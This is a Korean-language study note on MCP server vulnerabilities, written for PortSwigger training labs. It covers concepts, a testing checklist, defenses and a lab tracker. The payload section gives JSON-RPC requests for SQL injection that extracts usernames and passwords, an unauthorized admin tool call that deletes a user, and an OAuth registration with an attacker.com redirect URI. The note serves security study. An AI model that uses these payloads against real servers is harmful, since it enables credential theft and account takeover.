# MCP 서버 취약점

- 원문 주제: MCP server vulnerabilities
- 공식 랩 목록: [LABS.md](../../LABS.md#mcp-server)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

MCP(Model Context Protocol) 서버는 LLM에 **도구(tool)**를 제공한다. 그 도구가 받는 입력·수행 작업에 전통적 웹 취약점(SQLi, 접근 통제)이 그대로 나타나거나, MCP 특유의 인증·세션·OAuth 결함이 생긴다.

- 도구 입력의 인젝션(예: SQL)
- 도구의 접근 통제 누락(권한 밖 작업 수행)
- 숨긴 도구를 실제로는 제한하지 않음
- 인증 fail-open, 세션 ID를 인증에 오용, 동적 클라이언트 등록 악용(OAuth 계정 탈취)

## 공격 흐름 / 체크리스트

1. MCP 서버가 노출하는 도구와 각 파라미터를 열거한다.
2. 도구 입력이 백엔드(DB, 파일, API)로 흘러가는지 보고 인젝션을 시험한다.
3. 권한이 없어야 할 도구/작업을 직접 호출해 접근 통제를 확인한다.
4. "숨겨진" 도구가 실제로 차단되는지(이름을 직접 지정) 본다.
5. 인증·세션·OAuth 흐름의 결함(fail-open, 세션 ID 신뢰, 동적 등록)을 점검한다.

## 자주 쓰는 페이로드

```text
# MCP는 /mcp 엔드포인트에 JSON-RPC로 호출한다 (LLM을 거치지 않고 직접 가능)
{"jsonrpc":"2.0","id":2,"method":"tools/list"}

# 도구 입력 SQLi (UNION)
{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"' UNION SELECT username, password FROM users--"}}}

# 접근 통제 (권한 밖 도구 직접 호출)
{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"admin_delete_user","arguments":{"id":"carlos"}}}

# 동적 클라이언트 등록 (OAuth) 악용
POST /register  {"redirect_uris":["https://attacker.com/cb"]}
```

## 방어 방법

- 도구 입력을 **검증·파라미터 바인딩**하고, 각 도구에 자체 인가를 건다.
- 도구를 숨기는 것으로 보호하지 말고 실제로 접근을 제한한다.
- 인증은 fail-closed로 설계하고, 세션 ID를 인증 수단으로 쓰지 않는다.
- OAuth 동적 등록의 `redirect_uri`를 엄격히 검증한다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [MCP 서버 도구의 SQL 인젝션](https://portswigger.net/web-security/mcp/lab-sql-injection-in-an-mcp-tool) |[풀이](01-sql-injection-in-an-mcp-tool.md) |
| ⬜ | 🟢 초급 | [MCP 서버 도구의 접근 통제 결함](https://portswigger.net/web-security/mcp/lab-broken-access-control-in-an-mcp-tool) |[풀이](02-broken-access-control-in-an-mcp-tool.md) |
| ⬜ | 🟢 초급 | [도구를 숨기기만 하고 제한하지 않는 MCP 서버](https://portswigger.net/web-security/mcp/lab-mcp-server-hides-tools-without-restricting-them) |[풀이](03-mcp-server-hides-tools-without-restricting-them.md) |
| ⬜ | 🟡 중급 | [인증 실패 시 열린 채로 동작하는(fail-open) MCP 서버](https://portswigger.net/web-security/mcp/lab-mcp-server-authentication-fails-open) |[풀이](04-mcp-server-authentication-fails-open.md) |
| ⬜ | 🟡 중급 | [인증에 MCP 세션 ID를 쓰는 경우](https://portswigger.net/web-security/mcp/lab-mcp-session-id-used-for-authentication) |[풀이](05-mcp-session-id-used-for-authentication.md) |
| ⬜ | 🔴 고급 | [동적 클라이언트 등록을 통한 MCP OAuth 계정 탈취](https://portswigger.net/web-security/mcp/lab-mcp-oauth-account-takeover-via-dynamic-client-registration) |[풀이](06-mcp-oauth-account-takeover-via-dynamic-client-registration.md) |

## 참고

- [PortSwigger — MCP server vulnerabilities](https://portswigger.net/web-security/mcp)
